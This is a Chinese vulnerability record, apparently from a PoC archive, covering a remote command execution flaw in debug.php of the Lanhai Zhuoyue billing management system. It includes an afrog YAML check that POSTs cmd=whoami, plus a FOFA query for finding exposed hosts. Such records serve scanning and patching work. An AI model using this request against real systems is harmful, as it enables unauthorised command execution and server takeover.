---
title: 'lanhai-jifei-debug-rce: 蓝海卓越 计费管理系统 debug.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 蓝海卓越 计费管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lanhai-jifei-debug-rce.yaml
biupoc_url: https://poc.biu.life/ti/UGxxinKIlClzW8WG6FxGsoF2MG7YLlzYfvxWUXyD5WltCYd5GgTSaxry7UVF8Nsiqqa4j3K_gBK7Ya2DCSjfv7Dhg5OIVCE4NYw1PY5BqKcuTc1LBFVzMnNozZ0sRnKL-17bFhSeOyZ2XZBNyLXSbjSsFuLe
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8debug.php%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/lanyincao/p/14791434.html
- https://blog.csdn.net/qq_35938621/article/details/124247253
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-debug.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2246.html
- https://cn-sec.com/archives/377627.html
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8debug.php%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%98%9F%E9%94%90%E8%93%9D%E6%B5%B7/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20debug.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
---

# lanhai-jifei-debug-rce: 蓝海卓越 计费管理系统 debug.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UGxxinKIlClzW8WG6FxGsoF2MG7YLlzYfvxWUXyD5WltCYd5GgTSaxry7UVF8Nsiqqa4j3K_gBK7Ya2DCSjfv7Dhg5OIVCE4NYw1PY5BqKcuTc1LBFVzMnNozZ0sRnKL-17bFhSeOyZ2XZBNyLXSbjSsFuLe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝海卓越 计费管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

蓝海卓越认证计费管理系统是一套以实现网络运营为基础，增强全局安全为中心，提高管理效率为目的的网络安全运营管理系统，提供“高安全、可运营、易管理”的运营管理体验。另外，友好的Web访问管理的方式，为用户提供更好用、易用的方式，更贴心的使用形式。蓝海卓越认证计费管理系统存在命令注入漏洞，攻击者可以通过指定接口执行任意命令，获取服务器管理权限。fofa: title=="蓝海卓越计费管理系统"

## PoC

```yaml
id: lanhai-jifei-debug-rce

info:
  name: 蓝海卓越 计费管理系统 debug.php 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    蓝海卓越认证计费管理系统是一套以实现网络运营为基础，增强全局安全为中心，提高管理效率为目的的网络安全运营管理系统，提供“高安全、可运营、易管理”的运营管理体验。另外，友好的Web访问管理的方式，为用户提供更好用、易用的方式，更贴心的使用形式。蓝海卓越认证计费管理系统存在命令注入漏洞，攻击者可以通过指定接口执行任意命令，获取服务器管理权限。
    fofa: title=="蓝海卓越计费管理系统"
  reference:
    - https://mp.weixin.qq.com/s/gqlfmCYXA9xX5Ku-36ixaQ

rules:
  r0:
    request:
      method: POST
      path: /debug.php?_t=0.01693626099009471
      body: |
        cmd=whoami
    expression: response.status == 200 && response.headers["content-type"].contains("text/html")  && response.body.bcontains(b'toor')
expression: r0()
```

独立文件：[`pocs/2025/2025_lanhai-jifei-debug-rce-蓝海卓越-计费管理系统-debug-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_lanhai-jifei-debug-rce-蓝海卓越-计费管理系统-debug-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lanhai-jifei-debug-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8debug.php%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/lanyincao/p/14791434.html
- https://blog.csdn.net/qq_35938621/article/details/124247253
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-debug.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2246.html
- https://cn-sec.com/archives/377627.html
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8debug.php%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%98%9F%E9%94%90%E8%93%9D%E6%B5%B7/%E8%93%9D%E6%B5%B7%E5%8D%93%E8%B6%8A%E8%AE%A1%E8%B4%B9%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20debug.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
